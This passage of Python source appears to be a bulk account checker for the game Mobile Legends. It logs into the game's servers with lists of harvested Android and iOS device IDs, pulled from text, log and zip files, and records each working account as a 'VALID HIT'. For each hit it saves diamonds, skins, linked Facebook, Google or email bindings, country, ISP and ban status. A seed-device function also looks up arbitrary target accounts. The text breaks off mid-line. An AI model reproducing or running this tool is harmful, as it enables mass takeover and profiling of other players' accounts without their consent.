    t136 = p.get(136, {})
    cp = t136.get(9, 0) if isinstance(t136, dict) else 0
    out["collector_point"] = as_int(cp, 0)
    t118 = (role_info.get(118) if isinstance(role_info, dict) else None) or p.get(118)
    parsed = parse_skin_counts(t118) if t118 else {}
    out["supreme_skins"]     = as_int(parsed.get("Supreme Skins", 0))
    out["grand_skins"]       = as_int(parsed.get("Grand Skins", 0))
    out["exquisite_skins"]   = as_int(parsed.get("Exquisite Skins", 0))
    out["deluxe_skins"]      = as_int(parsed.get("Deluxe Skins", 0))
    out["exceptional_skins"] = as_int(parsed.get("Exceptional Skins", 0))
    out["common_skins"]      = as_int(parsed.get("Common Skins", 0))
    wc = role_info.get(22, 0) if isinstance(role_info, dict) else 0
    tb = role_info.get(77, 0) if isinstance(role_info, dict) else 0
    if not tb: tb = as_int(p.get(17, 0))
    wfr = wc if wc else as_int(p.get(18, 0))
    if tb > 0 and wfr > 0:
        wr = (wfr / tb) * 100
        out["win_rate"] = f"{min(wr,100):.1f}% (approx)" if wr > 100 else f"{wr:.1f}%"
    else:
        out["win_rate"] = "N/A"
    out["total_battles"] = tb
    diamonds = 0; bp = 0
    if isinstance(role_info, dict):
        cur = role_info.get(111)
        if isinstance(cur, dict):
            diamonds = int(cur.get(0, 0) or 0)
            bp = int(cur.get(1, 0) or 0)
        elif isinstance(cur, int):
            diamonds = int(cur or 0)
    out["diamonds"] = diamonds
    out["battle_points"] = bp if bp else as_int(p.get(83, 0))
    restriction = "None"
    t117 = (role_info.get(117) if isinstance(role_info, dict) else None) or p.get(117)
    if t117 is not None:
        raw = t117.get(0, 0) if isinstance(t117, dict) else (int(t117) if isinstance(t117, int) else 0)
        pct = round(((int(raw) + 1) / 7) * 100, 1)
        risk = "Low Risk" if pct < 30 else ("Medium Risk" if pct < 60 else "High Risk")
        out["restriction_flags"] = f"{pct}% ({risk})"
    else:
        out["restriction_flags"] = restriction
    SL_TAGS = [21, 47, 50]; sl_exp = 0
    for t in SL_TAGS:
        if sl_exp: break
        if isinstance(role_info, dict):
            v = role_info.get(t, 0) or 0
            if isinstance(v, int) and v > 1700000000: sl_exp = v
    for t in SL_TAGS:
        if sl_exp: break
        v = p.get(t, 0) or 0
        if isinstance(v, int) and v > 1700000000: sl_exp = v
    out["starlight_user"] = ("Yes" if sl_exp > time.time() else "No") if sl_exp else "No"
    out["starlight_expiry"] = fmt_ts(sl_exp) if sl_exp else "N/A"
    sl_count = 0
    if isinstance(role_info, dict): sl_count = role_info.get(60, 0)
    out["starlight_count"] = sl_count if sl_count else None
    mcl = 0
    if isinstance(role_info, dict): mcl = role_info.get(46, 0)
    if not mcl: mcl = as_int(p.get(104, p.get(103, 0)))
    out["mcl_champion_wins"] = mcl
    ld = p.get(71)
    if ld and isinstance(ld, list) and len(ld) >= 2:
        out["location"] = ", ".join(str(x) for x in ld)
    else:
        out["location"] = "NOT FOUND"
    fb = p.get(6, 0)
    age_ts = creation_ts if (creation_ts and creation_ts >= MIN_TS) else (fb if (fb and fb >= MIN_TS) else 0)
    age = "N/A"
    if age_ts:
        try:
            import datetime as _dt
            now = _dt.datetime.now(_dt.timezone.utc)
            start = _dt.datetime.fromtimestamp(age_ts, _dt.timezone.utc)
            d = (now - start).days
            y, m, r = d // 365, (d % 365) // 30, d % 30
            age = f"{y}y {m}m {r}d" if y else (f"{m}m {r}d" if m else f"{d}d")
        except Exception: pass
    out["account_age"] = age
    out["achievement_points"] = as_int(p.get(7, 0))
    out["rating_score"] = as_int(p.get(9, 0))
    followers = 0
    if isinstance(role_info, dict): followers = role_info.get(23, 0)
    if not followers: followers = as_int(p.get(15, 0))
    out["followers"] = followers
    out["popularity"] = as_int(p.get(14, 0))
    bio = p.get(24, "")
    out["bio"] = bio.strip() if isinstance(bio, str) and bio.strip() else None
    likes = 0
    if isinstance(role_info, dict): likes = role_info.get(24, 0)
    if not likes: likes = as_int(p.get(61, 0))
    out["likes"] = likes
    credits = "N/A"; csv = 0
    if isinstance(role_info, dict): csv = role_info.get(20, 0)
    if csv and isinstance(csv, int) and csv > 0: credits = f"{csv}/110"
    else:
        cfb = p.get(80, 0)
        if cfb and isinstance(cfb, int) and cfb > 0: credits = f"{cfb}/110"
    out["credits_score"] = credits
    t135 = p.get(135, {})
    aff_lvl = t135.get(1, 0) if isinstance(t135, dict) else 0
    AFF = {0:"None",1:"Bronze",2:"Silver",3:"Gold",4:"Platinum",5:"Diamond"}
    aff_tier = AFF.get(aff_lvl, f"Level {aff_lvl}") if aff_lvl else "None"
    aff_names = []
    if isinstance(role_info, dict):
        t82 = role_info.get(82, [])
        if isinstance(t82, list):
            for e in t82:
                if isinstance(e, dict):
                    n = e.get(2, "")
                    if n and isinstance(n, str): aff_names.append(n)
    out["affinity"] = ", ".join(aff_names) if aff_names else aff_tier
    sq_icon = p.get(31, "")
    sq_name = str(p.get(30, "")).replace("`", "").strip()
    out["squad"] = f"{sq_icon} {sq_name}".strip() if sq_name else "—"
    squad_id = 0
    if isinstance(role_info, dict): squad_id = role_info.get(34, 0)
    if not squad_id: squad_id = p.get(34, p.get(28, 0))
    out["squad_id"] = f"Squad ID: {squad_id}" if squad_id else "N/A"
    ls_ts = p.get(176, 0)
    out["latest_skin_date"] = fmt_ts(ls_ts) if ls_ts else "N/A"
    ls_id = p.get(175, 0)
    out["latest_skin_id"] = str(ls_id) if ls_id else None
    dia_ts = p.get(42, 0)
    out["last_diamond_purchase"] = fmt_ts(dia_ts) if (dia_ts and isinstance(dia_ts, int) and dia_ts > 1000000000) else "N/A"
    emblem = "N/A"
    if isinstance(role_info, dict):
        t101 = role_info.get(101, {})
        if isinstance(t101, dict) and t101:
            EM = {1:"Fighter",2:"Assassin",3:"Mage",4:"Marksman",5:"Support",6:"Tank",7:"Common"}
            parts = [f"{EM.get(eid, f'E{eid}')}:Lv{t101[eid]}" for eid in sorted(t101.keys())]
            emblem = ", ".join(parts) if parts else "N/A"
    out["emblem_levels"] = emblem if emblem != "N/A" else None

    v2l = "N/A"
    if v2l_data and isinstance(v2l_data, dict):
        src = v2l_data.get("_source", 0)
        dat = v2l_data.get("_data", {})
        if src == 10208:
            for tg in (10, 11):
                v = dat.get(tg)
                if v is not None:
                    try: v2l = "Enabled" if int(v) > 0 else "Disabled"; break
                    except: pass
        else:
            for tg in (0, 2, 3, 5):
                v = dat.get(tg)
                if v is not None:
                    try: v2l = "Enabled" if int(v) > 0 else "Disabled"; break
                    except: pass
    out["v2l_status"] = v2l

    return out

def _banned_dict(device_id, c):
    info = c.ban_info or {}
    return {
        "status": "banned",
        "device_id": device_id,
        "account_id": c.account_id,
        "zone_id": c.zone_id,
        "ban_reason": info.get("reason_name") or info.get("ban_code") or "unknown",
        "ban_duration": ban_dur(info) or "-",
    }

def _detect_bindings(p):
    if not isinstance(p, dict):
        return "Device Only"
    binds = []
    for tag, keys in (
        ("Facebook", (100, 101, 102, 110)),
        ("Google",   (103, 104, 111)),
        ("TikTok",   (105, 112)),
        ("Moonton",  (9, 11, 12, 13)),
        ("Apple",    (106, 113)),
        ("VK",       (107,)),
        ("Telegram", (108,)),
    ):
        for k in keys:
            v = p.get(k)
            if v is None: continue
            if isinstance(v, (str, int)) and str(v).strip() not in ("", "0"):
                binds.append(tag); break
            if isinstance(v, (dict, list)) and v:
                binds.append(tag); break
    for k, v in p.items():
        if not isinstance(v, str): continue
        low = v.lower()
        if "@" in v and "." in v.split("@")[-1] and len(v) < 80:
            if "Mail" not in binds: binds.append("Mail")
        if "facebook" in low and "Facebook" not in binds: binds.append("Facebook")
        if "google" in low and "Google" not in binds: binds.append("Google")
        if "tiktok" in low and "TikTok" not in binds: binds.append("TikTok")
        if "apple" in low and "Apple" not in binds: binds.append("Apple")
    return ", ".join(dict.fromkeys(binds)) if binds else "Device Only"

def _seed_lookup(target_acc, target_zone):
    lookup_data = None
    role_info = None
    _pids = []
    seed_dev = random.choice(SEED_DEVICES)
    try:
        sc = GameConn(seed_dev, connect_timeout=CONNECT_TIMEOUT, recv_timeout=RECV_TIMEOUT)
        sc.connect(LOGIN_HOST, LOGIN_PORT)
        sc.send(1, SdpStruct({0: seed_dev, 1: f"gps_adid={sc.adid}&android_id={sc.android}&device_unique_id={sc.imei}", 2: CLIENT_VERSION, 3: CHANNEL, 4: "en"}))
        sl = None
        for _ in range(3):
            pid, res = sc.recv()
            if pid == 2 and res: sl = res; break
            if pid in (None, -1): break
        if sl:
            sc.account_id = int(sl.get(0, 0) or 0)
            sc.session_key = str(sl.get(1, ""))
            zd = sl.get(2)
            if isinstance(zd, dict): sc.zone_id = zd.get(0, 0)
            elif isinstance(zd, (list, tuple)): sc.zone_id = zd[0] if zd else 0
            else:
                try: sc.zone_id = int(zd or 0)
                except (ValueError, TypeError): sc.zone_id = 0
            sc.send(5, SdpStruct({0: sc.account_id, 1: sc.session_key, 2: CLIENT_VERSION, 5: sc.zone_id or 2001, 6: CHANNEL}))
            gh = None; gp = None
            for _ in range(5):
                pid, res = sc.recv()
                if pid == 6 and res:
                    addr = str(res.get(1, ""))
                    if ":" in addr:
                        try:
                            h, pt = addr.rsplit(":", 1); gh = h; gp = int(pt); break
                        except (ValueError, TypeError): pass
                if pid in (None, -1): break
            if gh:
                sc.close()
                sc.connect(gh, gp)
                sc.send(10001, SdpStruct({0: sc.account_id, 1: sc.session_key, 2: sc.zone_id, 4: CLIENT_VERSION, 13: CHANNEL, 15: seed_dev}))
                sc.send(10101, SdpStruct({0: 0, 2: 2}))
                for _ in range(8):
                    pid, res = sc.recv()
                    if pid == 10002: break
                    if pid in (None, -1): break
                sc.send(11153, SdpStruct({1: int(target_acc)}))
                miss = 0
                while True:
                    pid, res = sc.recv()
                    _pids.append((pid, sc.last_header_size))
                    if pid == 11154:
                        lookup_data = res; break
                    if pid == 10002: continue
                    if pid == 20001:
                        miss += 1
                        if sc.last_header_size < 100 and miss >= 2: break
                        continue
                    if pid in (None, -1): break
                if lookup_data:
                    sc.send(10143, SdpStruct({0: int(target_acc), 1: int(target_zone)}))
                    for _ in range(4):
                        pid, res = sc.recv()
                        if pid == 10144 and isinstance(res, (dict, SdpStruct)):
                            role_info = dict(res); break
                        if pid in (None, -1): break
        sc.close()
    except Exception as e:
        _pids.append(("exc", str(type(e))))
    return lookup_data, role_info, _pids

def _check_device_once(device_id, single_check=False):
    c = GameConn(device_id,
                 connect_timeout=CONNECT_TIMEOUT,
                 recv_timeout=RECV_TIMEOUT)
    try:
        try:
            c.connect(LOGIN_HOST, LOGIN_PORT)
        except Exception:
            return {"status": "failed", "device_id": device_id, "error": "connect fail"}

        c.send(1, SdpStruct({
            0: device_id,
            1: f"gps_adid={c.adid}&android_id={c.android}&device_unique_id={c.imei}",
            2: CLIENT_VERSION, 3: CHANNEL, 4: "en",
        }))
        login_res = None
        for _ in range(3):
            pid, res = c.recv()
            if c.ban_seen:
                return _banned_dict(device_id, c)
            if pid == 2 and res:
                login_res = res
                break
            if pid in (None, -1):
                break
        if login_res is None:
            if c.ban_seen:
                return _banned_dict(device_id, c)
            return {"status": "failed", "device_id": device_id, "error": "login"}

        acc = int(login_res.get(0, 0) or 0)
        if acc < MIN_ACCOUNT_ID:
            if c.ban_seen:
                return _banned_dict(device_id, c)
            return {"status": "failed", "device_id": device_id, "error": "guest"}

        c.account_id = acc
        c.session_key = str(login_res.get(1, ""))
        zd = login_res.get(2)
        if isinstance(zd, dict):
            c.zone_id = zd.get(0, 0)
        elif isinstance(zd, (list, tuple)):
            c.zone_id = zd[0] if zd else 0
        else:
            try: c.zone_id = int(zd or 0)
            except (ValueError, TypeError): c.zone_id = 0

        c.creation_ts = login_res.get(19, 0) or 0
        login_country = login_res.get(9, "")
        isp           = login_res.get(15, "")
        login_type    = login_res.get(13)

        c.send(5, SdpStruct({
            0: c.account_id, 1: c.session_key, 2: CLIENT_VERSION,
            5: c.zone_id or 2001, 6: CHANNEL,
        }))
        game_host = None
        game_port = None
        for _ in range(5):
            pid, res = c.recv()
            if c.ban_seen:
                return _banned_dict(device_id, c)
            if pid == 6 and res:
                addr = str(res.get(1, ""))
                if ":" in addr:
                    try:
                        h, p = addr.rsplit(":", 1)
                        game_host = h
                        game_port = int(p)
                        break
                    except (ValueError, TypeError):
                        pass
            if pid in (None, -1):
                break
        if not game_host:
            if c.ban_seen:
                return _banned_dict(device_id, c)
            return {"status": "failed", "device_id": device_id, "error": "gateway"}

        c.close()
        try:
            c.connect(game_host, game_port)
        except Exception:
            return {"status": "failed", "device_id": device_id, "error": "game connect"}

        c.send(10001, SdpStruct({
            0: c.account_id, 1: c.session_key, 2: c.zone_id,
            4: CLIENT_VERSION, 13: CHANNEL, 15: device_id,
        }))
        c.send(10101, SdpStruct({0: 0, 2: 2}))
        got_handshake = False
        for _ in range(8):
            pid, res = c.recv()
            if c.ban_seen:
                return _banned_dict(device_id, c)
            if pid == 10002:
                got_handshake = True
                break
            if pid in (None, -1):
                break
        if not got_handshake:
            if c.ban_seen:
                return _banned_dict(device_id, c)
            return {"status": "failed", "device_id": device_id, "error": "handshake"}
        if c.ban_seen:
            return _banned_dict(device_id, c)

        _lookup_pids = []
        lookup_data = None
        try:
            c.send(11153, SdpStruct({1: int(c.account_id)}))
            miss = 0
            while True:
                pid, res = c.recv()
                _lookup_pids.append((pid, c.last_header_size))
                if c.ban_seen:
                    _debug_lookup(device_id, _lookup_pids, "banned")
                    return _banned_dict(device_id, c)
                if pid == 11154:
                    lookup_data = res
                    break
                if pid == 10002:
                    continue
                if pid == 20001:
                    miss += 1
                    if c.last_header_size < 100 and miss >= 2:
                        break
                    continue
                if pid in (None, -1):
                    break
        except Exception as e:
            _lookup_pids.append(("exc", type(e).__name__))
            lookup_data = None
        finally:
            _debug_lookup(device_id, _lookup_pids, "hit" if lookup_data else "miss")

        p = {}
        if lookup_data:
            try:
                row = lookup_data.get(0)
                if row and len(row) > 0:
                    cand = row[0]
                    if isinstance(cand, dict):
                        p = cand
            except Exception:
                p = {}
        if not isinstance(p, dict):
            p = {}

        role_info = None
        v2l_data = None
        try:
            c.send(10143, SdpStruct({0: int(c.account_id), 1: int(c.zone_id)}))
            for _ in range(4):
                pid, res = c.recv()
                if pid == 10144 and isinstance(res, (dict, SdpStruct)):
                    role_info = dict(res)
                    break
                if pid in (None, -1):
                    break
        except Exception:
            pass

        try:
            v2l_data = c.get_v2l_status(int(c.account_id), int(c.zone_id))
        except Exception:
            pass

        cp = 0
        t136 = p.get(136, {})
        if isinstance(t136, dict):
            cp = as_int(t136.get(9, 0))

        created_ts = None
        fb = p.get(6, 0)
        if isinstance(fb, int) and fb >= 1451577600:
            created_ts = fb
        elif isinstance(c.creation_ts, int) and c.creation_ts >= 1451577600:
            created_ts = c.creation_ts

        country = str(p.get(97, "") or p.get(87, "") or login_country or "")
        title, level = collector_split(cp)

        out = {
            "status": "ok",
            "device_id": device_id,
            "account_id": c.account_id,
            "zone_id": c.zone_id,
            "name": str(p.get(2, "Unknown") or "Unknown"),
            "level": as_int(p.get(3, 0)),
            "current_rank": map_rank(p.get(8)),
            "current_rank_ord": as_int(p.get(8)),
            "highest_rank": map_rank(p.get(95)),
            "highest_rank_ord": as_int(p.get(95)),
            "hero_count": as_int((role_info.get(9) if isinstance(role_info, dict) else None) or p.get(4, 0)),
            "skin_count": as_int(p.get(83, 0)),
            "collector_point": cp,
            "collector_title": title,
            "collector_level": level,
            "creation_ts": created_ts,
            "last_login_ts": as_int(p.get(5, 0)),
            "country": country,
            "isp": isp,
            "login_type": login_type,
        }
        out.update(_enrich(p, role_info, v2l_data, created_ts))
        out["bindings"] = _detect_bindings(p)
        return out

    except Exception as e:
        return {"status": "error", "device_id": device_id, "error": type(e).__name__}
    finally:
        c.close()

def check_device(device_id, max_tries=None, single_check=False):
    r = _check_device_once(device_id)
    if r.get("status") in ("ok", "banned"):
        return r
    return _check_device_once(device_id)

def _short_dev(dev):
    return dev

def format_single(r):
    if r["status"] == "ok":
        title = r.get('collector_title','-')
        lvl = r.get('collector_level','')
        cdisp = f"{title} {lvl}".strip() if title and title != "No Tier" else "No Tier"
        return "\n".join([
            f"  {'NAME:':<25} {r.get('name','-')}",
            f"  {'LEVEL:':<25} {r.get('level','-')}",
            f"  {'UID:':<25} {r.get('account_id','-')}",
            f"  {'Zone:':<25} {r.get('zone_id','-')}",
            f"  {'Country:':<25} {r.get('country','-') or '-'}",
            f"  {'Creation Date:':<25} {fmt_ts(r.get('creation_ts'), full=True) or '-'}",
            f"  {'Account Age:':<25} {r.get('account_age','N/A')}",
            f"  {'Last Login:':<25} {fmt_ts(r.get('last_login_ts')) or '-'}",
            f"  {'Location:':<25} {r.get('location','N/A')}",
            " ",
            f"  {'CURRENT RANK:':<25} {r.get('current_rank','-')}",
            f"  {'HIGHEST RANK:':<25} {r.get('highest_rank','-')}",
            f"  {'Win Rate:':<25} {r.get('win_rate','N/A')}",
            f"  {'Total Battles:':<25} {r.get('total_battles',0)}",
            f"  {'MCL Champion Wins:':<25} {r.get('mcl_champion_wins',0)}",
            f"  {'Achievement Points:':<25} {r.get('achievement_points',0)}",
            f"  {'Rating Score:':<25} {r.get('rating_score',0)}",
            " ",
            f"  {'Hero Count:':<25} {r.get('hero_count',0)}",
            f"  {'Skin Count:':<25} {r.get('skin_count',0)}",
            f"  {'Supreme Skins:':<25} {r.get('supreme_skins',0)}",
            f"  {'Grand Skins:':<25} {r.get('grand_skins',0)}",
            f"  {'Exquisite Skins:':<25} {r.get('exquisite_skins',0)}",
            f"  {'Deluxe Skins:':<25} {r.get('deluxe_skins',0)}",
            f"  {'Exceptional Skins:':<25} {r.get('exceptional_skins',0)}",
            f"  {'Common Skins:':<25} {r.get('common_skins',0)}",
            " ",
            f"  {'Collector Point:':<25} {r.get('collector_point',0)}",
            f"  {'Collector Tier:':<25} {cdisp}",
            f"  {'Diamonds:':<25} {r.get('diamonds',0) or 0}",
            f"  {'Battle Points:':<25} {r.get('battle_points',0) or 0}",
            " ",
            f"  {'Squad:':<25} {r.get('squad','—')}",
            f"  {'Squad ID:':<25} {r.get('squad_id','N/A')}",
            f"  {'Followers:':<25} {r.get('followers',0)}",
            f"  {'Likes:':<25} {r.get('likes',0)}",
            f"  {'Popularity:':<25} {r.get('popularity',0)}",
            f"  {'Affinity:':<25} {r.get('affinity','N/A')}",
            f"  {'Credits Score:':<25} {r.get('credits_score','N/A')}",
            " ",
            f"  {'V2L Status:':<25} {r.get('v2l_status','N/A')}",
            f"  {'Starlight User:':<25} {r.get('starlight_user','N/A')}",
            f"  {'Starlight Expiry:':<25} {r.get('starlight_expiry','N/A')}",
            f"  {'Restriction Flags:':<25} {r.get('restriction_flags','None')}",
            f"  {'Latest Skin ID:':<25} {r.get('latest_skin_id') or 'N/A'}",
            f"  {'Latest Skin Date:':<25} {r.get('latest_skin_date','N/A')}",
            f"  {'Last Diamond Buy:':<25} {r.get('last_diamond_purchase','N/A')}",
            f"  {'Emblems:':<25} {r.get('emblem_levels') or 'N/A'}",
            f"  {'Bindings:':<25} {r.get('bindings','Device Only')}",
        ])
    if r["status"] == "banned":
        return "\n".join([
            f"  {'Device ID:':<25} {r.get('device_id','-')}",
            f"  {'Account ID:':<25} {r.get('account_id','-')}",
            f"  {'Server ID:':<25} {r.get('zone_id','-')}",
            f"  {'Status:':<25} BANNED",
            f"  {'Reason:':<25} {r.get('ban_reason','-')}",
            f"  {'Duration:':<25} {r.get('ban_duration','-')}",
        ])
    return f"Device ID: {r['device_id']}\nStatus: FAILED\nReason: {r.get('error','?')}"

def format_single_admin(r):
    if r["status"] == "ok":
        title = r.get('collector_title','-')
        lvl = r.get('collector_level','')
        cdisp = f"{title} {lvl}".strip() if title and title != "No Tier" else "No Tier"
        return (f"Device ID: {r['device_id']}\n"
                f"Nickname: {r.get('name','-')} | Acc: {r.get('account_id','-')} | Server: {r.get('zone_id','-')}\n"
                f"Current Rank: {r.get('current_rank','-')} | Highest: {r.get('highest_rank','-')}\n"
                f"Created: {fmt_ts(r.get('creation_ts')) or '-'} | Last: {fmt_ts(r.get('last_login_ts')) or '-'}\n"
                f"Bindings: {r.get('bindings','Device Only')}\n"
                f"Collector: {cdisp} ({r.get('collector_point',0)})\n"
                f"Skins: total {r.get('skin_count',0)} / sup {r.get('supreme_skins',0)} / grd {r.get('grand_skins',0)} / "
                f"exq {r.get('exquisite_skins',0)} / dlx {r.get('deluxe_skins',0)} / "
                f"exc {r.get('exceptional_skins',0)} / cmn {r.get('common_skins',0)}")
    if r["status"] == "banned":
        return (f"{r['device_id']} | BANNED | "
                f"{r.get('ban_reason','-')} | {r.get('ban_duration','-')}")
    return f"{r['device_id']} | FAILED | {r.get('error','?')}"

def _decode_bytes(raw_bytes: bytes) -> str:
    if not raw_bytes: return ""
    if raw_bytes[:2] in (b"\xff\xfe", b"\xfe\xff"):
        try: return raw_bytes.decode("utf-16")
        except Exception: pass
    if raw_bytes.startswith(b"\xef\xbb\xbf"):
        try: return raw_bytes.decode("utf-8-sig")
        except Exception: pass
    for enc in ("utf-8", "utf-16", "utf-16-le", "utf-16-be", "latin-1"):
        try:
            return raw_bytes.decode(enc)
        except (UnicodeDecodeError, LookupError):
            continue
    return raw_bytes.decode("utf-8", errors="ignore")

def extract_ids_from_text(raw):
    if not raw: return []
    text = raw.replace("\r\n", "\n").replace("\n", "\n").replace("\r", "\n")
    text = text.replace("\x00", " ")
    out, seen = [], set()
    for line in text.splitlines():
        for m in AND_RE.finditer(line):
            body = m.group(0)[4:]
            key = ("and_" + body).lower()
            if key not in seen:
                seen.add(key); out.append("and_" + body)
    for m in IOS_RE.finditer(line):
        body = m.group(0)[4:]
        key = ("ios_" + body).lower()
        if key not in seen:
            seen.add(key); out.append("ios_" + body)
    if not out:
        flat = re.sub(r"\s+", " ", text)
        for m in AND_RE.finditer(flat):
            body = m.group(0)[4:]
            key = ("and_" + body).lower()
            if key not in seen:
                seen.add(key); out.append("and_" + body)
        for m in IOS_RE.finditer(flat):
            body = m.group(0)[4:]
            key = ("ios_" + body).lower()
            if key not in seen:
                seen.add(key); out.append("ios_" + body)
    return out

def extract_ids_from_file(path: Path):
    if path.suffix.lower() == ".zip":
        out, seen = [], set()
        try:
            with zipfile.ZipFile(path) as z:
                for info in z.infolist():
                    if info.is_dir(): continue
                    low = info.filename.lower()
                    if not any(low.endswith(e) for e in
                            (".txt", ".csv", ".log", ".json",
                             ".tsv", ".dat", ".list")):
                        if "." in Path(low).name: continue
                    try:
                        raw_bytes = z.read(info)
                    except Exception: continue
                    raw = _decode_bytes(raw_bytes)
                    for d in extract_ids_from_text(raw):
                        key = d.lower()
                        if key not in seen:
                            seen.add(key); out.append(d)
        except Exception as e:
            log(f"zip read err: {e}")
        return out
    try:
        raw_bytes = path.read_bytes()
    except Exception:
        return []
    return extract_ids_from_text(_decode_bytes(raw_bytes))

def parse_device_ids_file(path: Path):
    try:
        raw_bytes = path.read_bytes()
    except Exception:
        return []
    raw = _decode_bytes(raw_bytes)
    seen, out = set(), []
    for line in raw.splitlines():
        line = line.strip().strip('"').strip("'")
        if not line: continue
        m = DEVICE_ID_RE.search(line) or IOS_RE.search(line)
        if not m:
            continue
        d = m.group(0)
        key = d.lower()
        if key not in seen:
            seen.add(key); out.append(d)
    return out

def _fmt_ts_short(ts):
    if not isinstance(ts, int) or ts < 100000000: return "-"
    try:
        import datetime as _dt
        return (_dt.datetime.fromtimestamp(ts, _dt.timezone.utc)
                + _dt.timedelta(hours=8)).strftime("%Y-%m-%d %H:%M")
    except Exception: return "-"

def _format_hit_block(r, n):
    SEP = "=" * 70
    W = 25
    if r.get("status") == "ok":
        title = r.get('collector_title','-')
        lvl = r.get('collector_level','')
        cdisp = f"{title} {lvl}".strip() if title and title != "No Tier" else "No Tier"
        return "\n".join([
            SEP, f"VALID HIT #{n}", SEP,
            f"  {'Device ID:':<{W}} {r.get('device_id','N/A')}",
            f"  {'NAME:':<{W}} {r.get('name','N/A')}",
            f"  {'LEVEL:':<{W}} {r.get('level','N/A')}",
            f"  {'UID:':<{W}} {r.get('account_id','N/A')}",
            f"  {'Zone:':<{W}} {r.get('zone_id','N/A')}",
            f"  {'Country:':<{W}} {r.get('country','-') or '-'}",
            f"  {'Creation Date:':<{W}} {fmt_ts(r.get('creation_ts'), full=True) or '-'}",
            f"  {'Account Age:':<{W}} {r.get('account_age','N/A')}",
            f"  {'Last Login:':<{W}} {fmt_ts(r.get('last_login_ts')) or '-'}",
            f"  {'Location:':<{W}} {r.get('location','N/A')}",
            " ",
            f"  {'CURRENT RANK:':<{W}} {r.get('current_rank','N/A')}",
            f"  {'HIGHEST RANK:':<{W}} {r.get('highest_rank','N/A')}",
            f"  {'Win Rate:':<{W}} {r.get('win_rate','N/A')}",
            f"  {'Total Battles:':<{W}} {r.get('total_battles',0)}",
            f"  {'MCL Champion Wins:':<{W}} {r.get('mcl_champion_wins',0)}",
            f"  {'Achievement Points:':<{W}} {r.get('achievement_points',0)}",
            f"  {'Rating Score:':<{W}} {r.get('rating_score',0)}",
            " ",
            f"  {'Hero Count:':<{W}} {r.get('hero_count',0)}",
            f"  {'Skin Count:':<{W}} {r.get('skin_count',0)}",
            f"  {'Supreme Skins:':<{W}} {r.get('supreme_skins',0)}",
            f"  {'Grand Skins:':<{W}} {r.get('grand_skins',0)}",
            f"  {'Exquisite Skins:':<{W}} {r.get('exquisite_skins',0)}",
            f"  {'Deluxe Skins:':<{W}} {r.get('deluxe_skins',0)}",
            f"  {'Exceptional Skins:':<{W}} {r.get('exceptional_skins',0)}",
            f"  {'Common Skins:':<{W}} {r.get('common_skins',0)}",
            " ",
            f"  {'Collector Point:':<{W}} {r.get('collector_point',0)}",
            f"  {'Collector Tier:':<{W}} {cdisp}",
            f"  {'Diamonds:':<{W}} {r.get('diamonds',0) or 0}",
            f"  {'Battle Points:':<{W}} {r.get('battle_points',0) or 0}",
            " ",
            f"  {'Squad:':<{W}} {r.get('squad','—')}",
            f"  {'Squad ID:':<{W}} {r.get('squad_id','N/A')}",
            f"  {'Followers:':<{W}} {r.get('followers',0)}",
            f"  {'Likes:':<{W}} {r.get('likes',0)}",
            f"  {'Popularity:':<{W}} {r.get('popularity',0)}",
            f"  {'Affinity:':<{W}} {r.get('affinity','N/A')}",
            f"  {'Credits Score:':<{W}} {r.get('credits_score','N/A')}",
            " ",
            f"  {'V2L Status:':<{W}} {r.get('v2l_status','N/A')}",
            f"  {'Starlight User:':<{W}} {r.get('starlight_user','N/A')}",
            f"  {'Starlight Expiry:':<{W}} {r.get('starlight_expiry','N/A')}",
            f"  {'Restriction Flags:':<{W}} {r.get('restriction_flags','None')}",
            f"  {'Latest Skin ID:':<{W}} {r.get('latest_skin_id') or 'N/A'}",
            f"  {'Latest Skin Date:':<{W}} {r.get('latest_skin_date','N/A')}",
            f"  {'Last Diamond Buy:':<{W}} {r.get('last_diamond_purchase','N/A')}",
            f"  {'Emblems:':<{W}} {r.get('emblem_levels') or 'N/A'}",
            f"  {'Bindings:':<{W}} {r.get('bindings','Device Only')}",
            SEP, " ",
        ])
    if r.get("status") == "banned":
        return "\n".join([SEP, f"BANNED #{n}", SEP,
            f"  {'Device ID:':<{W}} {r.get('device_id','N/A')}",
            f"  {'Account ID:':<{W}} {r.get('account_id','N/A')}",
            f"  {'Server ID:':<{W}} {r.get('zone_id','N/A')}",
            f"  {'Reason:':<{W}} {r.get('ban_reason','N/A')}",
            f"  {'Duration:':<{W}} {r.get('ban_duration','N/A')}",
            SEP, " "])
    return " "

def _write_blocks(path, items):
    with path.open("w", encoding="utf-8") as f:
        for i, r in enumerate(items, 1):
            f.write(_format_hit_block(r, i))

def _write_summary(path, items):
    cols = ["device_id", "nickname", "account_id", "server_id", "current_rank", "highest_rank",
            "creation_date", "last_login", "country", "account_age", "location", "bindings",
            "collector_tier", "collector_points", "total_battles", "achievement_points",
            "rating_score", "win_rate", "hero_count", "skin_count",
            "supreme", "grand", "exquisite", "deluxe", "exceptional", "common",
            "diamonds", "battle_points", "followers", "likes", "popularity",
            "affinity", "credits_score", "squad", "squad_id",
            "starlight_user", "starlight_expiry", "restriction_flags",
            "latest_skin_id", "latest_skin_date", "last_diamond_buy", "status"]
    with path.open("w", encoding="utf-8") as f:
        f.write("|".join(cols) + "\n")
        for r in items:
            if r.get("status") == "ok":
                title = r.get('collector_title','')
                lvl = r.get('collector_level','')
                cdisp = f"{title} {lvl}".strip() if title and title != "No Tier" else "No Tier"
                row = [str(x) for x in [
                    r.get('device_id',''), r.get('name',''),
                    r.get('account_id',''), r.get('zone_id',''),
                    r.get('current_rank',''), r.get('highest_rank',''),
                    _fmt_ts_short(r.get('creation_ts')), _fmt_ts_short(r.get('last_login_ts')),
                    r.get('country','') or '', r.get('account_age',''),
                    r.get('location',''), r.get('bindings',''),
                    cdisp, r.get('collector_point',0), r.get('total_battles',0),
                    r.get('achievement_points',0), r.get('rating_score',0),
                    r.get('win_rate',''), r.get('hero_count',0), r.get('skin_count',0),
                    r.get('supreme_skins',0), r.get('grand_skins',0),
                    r.get('exquisite_skins',0), r.get('deluxe_skins',0),
                    r.get('exceptional_skins',0), r.get('common_skins',0),
                    r.get('diamonds',0), r.get('battle_points',0),
                    r.get('followers',0), r.get('likes',0), r.get('popularity',0),
                    r.get('affinity',''), r.get('credits_score',''),
                    r.get('squad',''), r.get('squad_id',''),
                    r.get('starlight_user',''), r.get('starlight_expiry',''),
                    r.get('restriction_flags',''),
                    r.get('latest_skin_id') or '', r.get('latest_skin_date',''),
                    r.get('last_diamond_purchase',''),
                    'CLEAN',
                ]]
                f.write("|".join(row) + "\n")
            elif r.get("status") == "banned":
                f.write(f"{r.get('device_id','')}|BANNED||||||||||||||||||||||||||||||||||||"
